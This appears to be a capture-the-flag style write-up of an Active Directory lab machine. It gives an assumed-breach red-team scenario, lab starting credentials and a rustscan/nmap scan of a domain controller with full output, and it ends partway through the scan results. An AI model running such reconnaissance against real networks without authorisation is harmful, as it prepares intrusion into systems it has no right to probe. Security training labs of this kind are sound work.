---
description: A cool Active Directory Box
cover: ../.gitbook/assets/arasaka-cover.jpeg
coverY: 267.8212290502793
coverHeight: 203
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - esc-1
  - generic-all
  - kerberoasting
  - active-directory
---

# Arasaka

{% embed url="https://www.hacksmarter.org/courses/f618f837-3060-40a3-81cf-31beeaadf37a" %}

## **Scenario**

You are a member of the Hack Smarter Red Team. This penetration test will operate under an assumed breach scenario, starting with valid credentials for a standard domain user, `faraday`.

The primary goal is to simulate a realistic attack, identifying and exploiting vulnerabilities to escalate privileges from a standard user to a Domain Administrator.

### Starting Credentials

```
faraday:hacksmarter123
```

## Enumeration

### Rustscan :

```
rustscan -a dc01.hacksmarter.local -- -sC -sV -Pn
```

```
└─# rustscan -a 10.0.20.73 -- -sC -sV -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
I scanned ports so fast, even my computer was surprised.

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.0.20.73:53
Open 10.0.20.73:88
Open 10.0.20.73:135
Open 10.0.20.73:139
Open 10.0.20.73:464
Open 10.0.20.73:445
Open 10.0.20.73:389
Open 10.0.20.73:636
Open 10.0.20.73:3268
Open 10.0.20.73:3269
Open 10.0.20.73:3389
Open 10.0.20.73:9389
Open 10.0.20.73:49664
Open 10.0.20.73:49668
Open 10.0.20.73:52176
Open 10.0.20.73:52196
Open 10.0.20.73:53741
Open 10.0.20.73:53744
Open 10.0.20.73:53754
Open 10.0.20.73:53770
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV -Pn" on ip 10.0.20.73
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-02 14:45 +0530
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 14:45
Completed NSE at 14:45, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 14:45
Completed NSE at 14:45, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 14:45
Completed NSE at 14:45, 0.00s elapsed
mass_dns: Using DNS server 10.186.64.122
mass_dns: Using DNS server 2409:40f4:f:720a::5a
Initiating Parallel DNS resolution of 1 host. at 14:45
Completed Parallel DNS resolution of 1 host. at 14:45, 0.00s elapsed
Initiating SYN Stealth Scan at 14:45
Scanning DC01.hacksmarter.local (10.0.20.73) [20 ports]
Discovered open port 53/tcp on 10.0.20.73
Discovered open port 3389/tcp on 10.0.20.73
Discovered open port 445/tcp on 10.0.20.73
Discovered open port 139/tcp on 10.0.20.73
Discovered open port 52196/tcp on 10.0.20.73
Discovered open port 3269/tcp on 10.0.20.73
Discovered open port 135/tcp on 10.0.20.73
Discovered open port 464/tcp on 10.0.20.73
Discovered open port 53754/tcp on 10.0.20.73
Discovered open port 49668/tcp on 10.0.20.73
Discovered open port 9389/tcp on 10.0.20.73
Discovered open port 53741/tcp on 10.0.20.73
Discovered open port 53744/tcp on 10.0.20.73
Discovered open port 53770/tcp on 10.0.20.73
Discovered open port 3268/tcp on 10.0.20.73
Discovered open port 389/tcp on 10.0.20.73
Discovered open port 49664/tcp on 10.0.20.73
Discovered open port 636/tcp on 10.0.20.73
Discovered open port 52176/tcp on 10.0.20.73
Discovered open port 88/tcp on 10.0.20.73
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-02 09:15:42Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-02T08:50:58
| Not valid after:  2027-12-02T08:50:58
| MD5:     3421 11c9 f34d cf5d e97c d763 00be db01
| SHA-1:   011e d842 fa41 161e fabf e84f f503 6f80 805a c2ca
| SHA-256: fdf7 25d9 6ab0 d846 51ec 5b73 1c9f 367b 4439 b691 51b5 aa5b a9c6 f4ae aa70 e353
| -----BEGIN CERTIFICATE-----
| MIIGWjCCBUKgAwIBAgITaQAAAAODSTQ8LegS7wAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr
| c21hcnRlcjEcMBoGA1UEAxMTaGFja3NtYXJ0ZXItREMwMS1DQTAeFw0yNjEyMDIw
| ODUwNThaFw0yNzEyMDIwODUwNThaMCExHzAdBgNVBAMTFkRDMDEuaGFja3NtYXJ0
| ZXIubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQDSqoWqgm1a
| zhFX/UXWY8ovNE7WtwAGamJd95bql4WUsFDco0gXc61k2xyfBnA5P62MWvC/zubj
| Az3/CckKjwsM0Q/KrfVDMFzFcAn09ejhlRoYo0c5k9looIJZ5FQYzGScABoFAeBC
| LOnfJhU65/MBkk5/6s5smRsvpe+EgwOlk6uX4mf6UcZYj8uQhhAC5NtEUFd9KolV
| MMLpNiw9BGXxq85pWjoBPjeIvAL5nwkWB3dhwF63WXnGl1lpmyfJTFoSQw0AgQDB
| luzwjaBaHTh7VSxL9r60bV7G4eg+a5A8P6smou7lG0xclkNy/OOTFM6n9UWIFrXh
| zLHcDeNosUWpAgMBAAGjggNYMIIDVDAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEA
| aQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsG
| AQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3
| DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQB
| LTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMH
| MB0GA1UdDgQWBBRpQMfihUnuouUkWrR3SjHPVSEeIzAfBgNVHSMEGDAWgBRyXthk
| ONN3zJPSEEp+rHeXhgFBMTCB1AYDVR0fBIHMMIHJMIHGoIHDoIHAhoG9bGRhcDov
| Ly9DTj1oYWNrc21hcnRlci1EQzAxLUNBLENOPURDMDEsQ049Q0RQLENOPVB1Ymxp
| YyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24s
| REM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlz
| dD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggrBgEF
| BQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPWhhY2tzbWFydGVy
| LURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/
| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo
| b3JpdHkwQgYDVR0RBDswOaAfBgkrBgEEAYI3GQGgEgQQPs7PEBOOh0WTDf6YzjqV
| BYIWREMwMS5oYWNrc21hcnRlci5sb2NhbDBPBgkrBgEEAYI3GQIEQjBAoD4GCisG
| AQQBgjcZAgGgMAQuUy0xLTUtMjEtMzE1NDQxMzQ3MC0zMzQwNzM3MDI2LTI3NDg3
| MjU3OTktMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEAE/MGbbbmwbMOUccb1QdrlfOd
| IY3tkpWbpX0f8sdbhS/BRqSuj412R7BR264/Giwx7s0uXVWeKTIJwjf17BO3xmP0
| 0EwKCxLJPn1QLs4EYMJ4bBXLAZPmLS3EF5sFhWSaWjA2HR2u3DvNMnbA9rgYjEWz
| HLxTEmpTV7iOzBRlbH0mlK+U6tEKht8wFuBR9SjJwxFMNL0bdM7/Eob0sa6ZrD0P
| sL4HJJQGgPBlLz36VtcelFB9JcT9lnysrwzOqc+W6MVV4GF289UIwQ/IarpTODXC
| /fTuatAPz0axEhxElK9G+UKyHT8V4HNlrDlxKuTCavEhDNXjdNtDKHQ+ZImeEA==
|_-----END CERTIFICATE-----
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-02T08:50:58
| Not valid after:  2027-12-02T08:50:58
| MD5:     3421 11c9 f34d cf5d e97c d763 00be db01
| SHA-1:   011e d842 fa41 161e fabf e84f f503 6f80 805a c2ca
| SHA-256: fdf7 25d9 6ab0 d846 51ec 5b73 1c9f 367b 4439 b691 51b5 aa5b a9c6 f4ae aa70 e353
| -----BEGIN CERTIFICATE-----
| MIIGWjCCBUKgAwIBAgITaQAAAAODSTQ8LegS7wAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr
| c21hcnRlcjEcMBoGA1UEAxMTaGFja3NtYXJ0ZXItREMwMS1DQTAeFw0yNjEyMDIw
| ODUwNThaFw0yNzEyMDIwODUwNThaMCExHzAdBgNVBAMTFkRDMDEuaGFja3NtYXJ0
| ZXIubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQDSqoWqgm1a
| zhFX/UXWY8ovNE7WtwAGamJd95bql4WUsFDco0gXc61k2xyfBnA5P62MWvC/zubj
| Az3/CckKjwsM0Q/KrfVDMFzFcAn09ejhlRoYo0c5k9looIJZ5FQYzGScABoFAeBC
| LOnfJhU65/MBkk5/6s5smRsvpe+EgwOlk6uX4mf6UcZYj8uQhhAC5NtEUFd9KolV
| MMLpNiw9BGXxq85pWjoBPjeIvAL5nwkWB3dhwF63WXnGl1lpmyfJTFoSQw0AgQDB
| luzwjaBaHTh7VSxL9r60bV7G4eg+a5A8P6smou7lG0xclkNy/OOTFM6n9UWIFrXh
| zLHcDeNosUWpAgMBAAGjggNYMIIDVDAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEA
| aQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsG
| AQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3
| DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQB
| LTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMH
| MB0GA1UdDgQWBBRpQMfihUnuouUkWrR3SjHPVSEeIzAfBgNVHSMEGDAWgBRyXthk
| ONN3zJPSEEp+rHeXhgFBMTCB1AYDVR0fBIHMMIHJMIHGoIHDoIHAhoG9bGRhcDov
| Ly9DTj1oYWNrc21hcnRlci1EQzAxLUNBLENOPURDMDEsQ049Q0RQLENOPVB1Ymxp
| YyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24s
| REM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlz
| dD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggrBgEF
| BQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPWhhY2tzbWFydGVy
| LURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/
| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo
| b3JpdHkwQgYDVR0RBDswOaAfBgkrBgEEAYI3GQGgEgQQPs7PEBOOh0WTDf6YzjqV
| BYIWREMwMS5oYWNrc21hcnRlci5sb2NhbDBPBgkrBgEEAYI3GQIEQjBAoD4GCisG
| AQQBgjcZAgGgMAQuUy0xLTUtMjEtMzE1NDQxMzQ3MC0zMzQwNzM3MDI2LTI3NDg3
| MjU3OTktMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEAE/MGbbbmwbMOUccb1QdrlfOd
| IY3tkpWbpX0f8sdbhS/BRqSuj412R7BR264/Giwx7s0uXVWeKTIJwjf17BO3xmP0
| 0EwKCxLJPn1QLs4EYMJ4bBXLAZPmLS3EF5sFhWSaWjA2HR2u3DvNMnbA9rgYjEWz
| HLxTEmpTV7iOzBRlbH0mlK+U6tEKht8wFuBR9SjJwxFMNL0bdM7/Eob0sa6ZrD0P
| sL4HJJQGgPBlLz36VtcelFB9JcT9lnysrwzOqc+W6MVV4GF289UIwQ/IarpTODXC
| /fTuatAPz0axEhxElK9G+UKyHT8V4HNlrDlxKuTCavEhDNXjdNtDKHQ+ZImeEA==
|_-----END CERTIFICATE-----
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-02T08:50:58
| Not valid after:  2027-12-02T08:50:58
| MD5:     3421 11c9 f34d cf5d e97c d763 00be db01
| SHA-1:   011e d842 fa41 161e fabf e84f f503 6f80 805a c2ca
| SHA-256: fdf7 25d9 6ab0 d846 51ec 5b73 1c9f 367b 4439 b691 51b5 aa5b a9c6 f4ae aa70 e353
| -----BEGIN CERTIFICATE-----
| MIIGWjCCBUKgAwIBAgITaQAAAAODSTQ8LegS7wAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr
| c21hcnRlcjEcMBoGA1UEAxMTaGFja3NtYXJ0ZXItREMwMS1DQTAeFw0yNjEyMDIw
| ODUwNThaFw0yNzEyMDIwODUwNThaMCExHzAdBgNVBAMTFkRDMDEuaGFja3NtYXJ0
| ZXIubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQDSqoWqgm1a
| zhFX/UXWY8ovNE7WtwAGamJd95bql4WUsFDco0gXc61k2xyfBnA5P62MWvC/zubj
| Az3/CckKjwsM0Q/KrfVDMFzFcAn09ejhlRoYo0c5k9looIJZ5FQYzGScABoFAeBC
| LOnfJhU65/MBkk5/6s5smRsvpe+EgwOlk6uX4mf6UcZYj8uQhhAC5NtEUFd9KolV
| MMLpNiw9BGXxq85pWjoBPjeIvAL5nwkWB3dhwF63WXnGl1lpmyfJTFoSQw0AgQDB
| luzwjaBaHTh7VSxL9r60bV7G4eg+a5A8P6smou7lG0xclkNy/OOTFM6n9UWIFrXh
| zLHcDeNosUWpAgMBAAGjggNYMIIDVDAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEA
| aQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsG
| AQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3
| DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQB
| LTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMH
| MB0GA1UdDgQWBBRpQMfihUnuouUkWrR3SjHPVSEeIzAfBgNVHSMEGDAWgBRyXthk
| ONN3zJPSEEp+rHeXhgFBMTCB1AYDVR0fBIHMMIHJMIHGoIHDoIHAhoG9bGRhcDov
| Ly9DTj1oYWNrc21hcnRlci1EQzAxLUNBLENOPURDMDEsQ049Q0RQLENOPVB1Ymxp
| YyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24s
| REM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlz
| dD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggrBgEF
| BQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPWhhY2tzbWFydGVy
| LURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/
| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo
| b3JpdHkwQgYDVR0RBDswOaAfBgkrBgEEAYI3GQGgEgQQPs7PEBOOh0WTDf6YzjqV
| BYIWREMwMS5oYWNrc21hcnRlci5sb2NhbDBPBgkrBgEEAYI3GQIEQjBAoD4GCisG
| AQQBgjcZAgGgMAQuUy0xLTUtMjEtMzE1NDQxMzQ3MC0zMzQwNzM3MDI2LTI3NDg3
| MjU3OTktMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEAE/MGbbbmwbMOUccb1QdrlfOd
| IY3tkpWbpX0f8sdbhS/BRqSuj412R7BR264/Giwx7s0uXVWeKTIJwjf17BO3xmP0
| 0EwKCxLJPn1QLs4EYMJ4bBXLAZPmLS3EF5sFhWSaWjA2HR2u3DvNMnbA9rgYjEWz
| HLxTEmpTV7iOzBRlbH0mlK+U6tEKht8wFuBR9SjJwxFMNL0bdM7/Eob0sa6ZrD0P
| sL4HJJQGgPBlLz36VtcelFB9JcT9lnysrwzOqc+W6MVV4GF289UIwQ/IarpTODXC
| /fTuatAPz0axEhxElK9G+UKyHT8V4HNlrDlxKuTCavEhDNXjdNtDKHQ+ZImeEA==
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-02T08:50:58
| Not valid after:  2027-12-02T08:50:58
| MD5:     3421 11c9 f34d cf5d e97c d763 00be db01
| SHA-1:   011e d842 fa41 161e fabf e84f f503 6f80 805a c2ca
| SHA-256: fdf7 25d9 6ab0 d846 51ec 5b73 1c9f 367b 4439 b691 51b5 aa5b a9c6 f4ae aa70 e353
| -----BEGIN CERTIFICATE-----
| MIIGWjCCBUKgAwIBAgITaQAAAAODSTQ8LegS7wAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr
| c21hcnRlcjEcMBoGA1UEAxMTaGFja3NtYXJ0ZXItREMwMS1DQTAeFw0yNjEyMDIw
| ODUwNThaFw0yNzEyMDIwODUwNThaMCExHzAdBgNVBAMTFkRDMDEuaGFja3NtYXJ0
| ZXIubG9jYWwwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQDSqoWqgm1a
| zhFX/UXWY8ovNE7WtwAGamJd95bql4WUsFDco0gXc61k2xyfBnA5P62MWvC/zubj
| Az3/CckKjwsM0Q/KrfVDMFzFcAn09ejhlRoYo0c5k9looIJZ5FQYzGScABoFAeBC
| LOnfJhU65/MBkk5/6s5smRsvpe+EgwOlk6uX4mf6UcZYj8uQhhAC5NtEUFd9KolV
| MMLpNiw9BGXxq85pWjoBPjeIvAL5nwkWB3dhwF63WXnGl1lpmyfJTFoSQw0AgQDB
| luzwjaBaHTh7VSxL9r60bV7G4eg+a5A8P6smou7lG0xclkNy/OOTFM6n9UWIFrXh
| zLHcDeNosUWpAgMBAAGjggNYMIIDVDAvBgkrBgEEAYI3FAIEIh4gAEQAbwBtAGEA
| aQBuAEMAbwBuAHQAcgBvAGwAbABlAHIwHQYDVR0lBBYwFAYIKwYBBQUHAwIGCCsG
| AQUFBwMBMA4GA1UdDwEB/wQEAwIFoDB4BgkqhkiG9w0BCQ8EazBpMA4GCCqGSIb3
| DQMCAgIAgDAOBggqhkiG9w0DBAICAIAwCwYJYIZIAWUDBAEqMAsGCWCGSAFlAwQB
| LTALBglghkgBZQMEAQIwCwYJYIZIAWUDBAEFMAcGBSsOAwIHMAoGCCqGSIb3DQMH
| MB0GA1UdDgQWBBRpQMfihUnuouUkWrR3SjHPVSEeIzAfBgNVHSMEGDAWgBRyXthk
| ONN3zJPSEEp+rHeXhgFBMTCB1AYDVR0fBIHMMIHJMIHGoIHDoIHAhoG9bGRhcDov
| Ly9DTj1oYWNrc21hcnRlci1EQzAxLUNBLENOPURDMDEsQ049Q0RQLENOPVB1Ymxp
| YyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENOPUNvbmZpZ3VyYXRpb24s
| REM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/Y2VydGlmaWNhdGVSZXZvY2F0aW9uTGlz
| dD9iYXNlP29iamVjdENsYXNzPWNSTERpc3RyaWJ1dGlvblBvaW50MIHLBggrBgEF
| BQcBAQSBvjCBuzCBuAYIKwYBBQUHMAKGgatsZGFwOi8vL0NOPWhhY2tzbWFydGVy
| LURDMDEtQ0EsQ049QUlBLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNl
| cnZpY2VzLENOPUNvbmZpZ3VyYXRpb24sREM9aGFja3NtYXJ0ZXIsREM9bG9jYWw/
| Y0FDZXJ0aWZpY2F0ZT9iYXNlP29iamVjdENsYXNzPWNlcnRpZmljYXRpb25BdXRo
| b3JpdHkwQgYDVR0RBDswOaAfBgkrBgEEAYI3GQGgEgQQPs7PEBOOh0WTDf6YzjqV
| BYIWREMwMS5oYWNrc21hcnRlci5sb2NhbDBPBgkrBgEEAYI3GQIEQjBAoD4GCisG
| AQQBgjcZAgGgMAQuUy0xLTUtMjEtMzE1NDQxMzQ3MC0zMzQwNzM3MDI2LTI3NDg3
| MjU3OTktMTAwMDANBgkqhkiG9w0BAQsFAAOCAQEAE/MGbbbmwbMOUccb1QdrlfOd
| IY3tkpWbpX0f8sdbhS/BRqSuj412R7BR264/Giwx7s0uXVWeKTIJwjf17BO3xmP0
| 0EwKCxLJPn1QLs4EYMJ4bBXLAZPmLS3EF5sFhWSaWjA2HR2u3DvNMnbA9rgYjEWz
| HLxTEmpTV7iOzBRlbH0mlK+U6tEKht8wFuBR9SjJwxFMNL0bdM7/Eob0sa6ZrD0P
| sL4HJJQGgPBlLz36VtcelFB9JcT9lnysrwzOqc+W6MVV4GF289UIwQ/IarpTODXC
| /fTuatAPz0axEhxElK9G+UKyHT8V4HNlrDlxKuTCavEhDNXjdNtDKHQ+ZImeEA==
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Issuer: commonName=DC01.hacksmarter.local
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-01T09:00:17
| Not valid after:  2027-06-02T09:00:17
| MD5:     2817 a88e 1dd2 9169 2439 597d 061e f038
| SHA-1:   5238 bc34 291e 9a89 47f2 d5d0 fb94 2fd3 6eba b22f
| SHA-256: cc91 3e98 feb0 2816 b104 47af 9351 1a71 9260 aef7 b8d3 50ef c471 e517 04f5 a0dc
| -----BEGIN CERTIFICATE-----
| MIIC8DCCAdigAwIBAgIQce5jgLI42JxHEi01Bqql1jANBgkqhkiG9w0BAQsFADAh
| MR8wHQYDVQQDExZEQzAxLmhhY2tzbWFydGVyLmxvY2FsMB4XDTI2MTIwMTA5MDAx
| N1oXDTI3MDYwMjA5MDAxN1owITEfMB0GA1UEAxMWREMwMS5oYWNrc21hcnRlci5s
| b2NhbDCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBAMeQULy26Nue4bGg
| Vgw1lqzqbgg+cB43oyvDI6PQNxnTYJAnyCXRjHA1oUYBwBxAbHFM4fiid571FSf0
| EGBkwX6/YK4sjoX9Kas+Rz5+lmQncypBn2P6E2efKtC4TKiplRybTBoz3n7jJZ02
| Frz8VBoyj0eKPWzHQ6kJYRvWc9xKMRnb0bn1bsroItFIzddQUH+jLZIavXbYUjhY
| g+llWe8wdg3z38Ctap6GYaRB2RktrTQPlK4rx+XbwIaKtxOTRmM0cozDusbLL/gB
| LyLb+kP4pWdLH4hX6lLKdqWa3i1iLvAclEsE8V4OVVAvzj6jgJP2ja6La1+sVNzO
| ozbj4BECAwEAAaMkMCIwEwYDVR0lBAwwCgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQw
| MA0GCSqGSIb3DQEBCwUAA4IBAQBW2bcXpG1js7JzcfmIhw5hQ+c/7666WIlv9XpG
| nggVsyyB8MWcxE0w+BcRwCLUcGLkbJmVOZpM4q9v/zR417MbLshwn1QC4uaQlpyJ
| r82NAcx1sYUBBFZ3YbhXsfTojL6knQyadP2it5hn01npniQvHKOk5twBc4ypZQr7
| FHfX/WyLD/nmYgRn5lf+E+FPOWx5cXa6AboM9XcA2iZ/n+I4kpA96IluyIKKLz/t
| kLcdMrTUYCZtO4rwOlejFt5c0C+bUe15nNEv4bGPZj+XlYmbNbd9KyH9zQl2eCYd
| PkRJUaVbzdRYH9pHKAZ2i7YBDMPkiM5vG3F9lWaWVBTtR9my
|_-----END CERTIFICATE-----
| rdp-ntlm-info:
|   Target_Name: HACKSMARTER
|   NetBIOS_Domain_Name: HACKSMARTER
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hacksmarter.local
|   DNS_Computer_Name: DC01.hacksmarter.local
|   DNS_Tree_Name: hacksmarter.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-02T09:16:35+00:00
|_ssl-date: 2026-12-02T09:16:54+00:00; -1s from scanner time.
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
52176/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
52196/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
53741/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
53744/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
53754/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
53770/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 40163/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 44930/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 18101/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
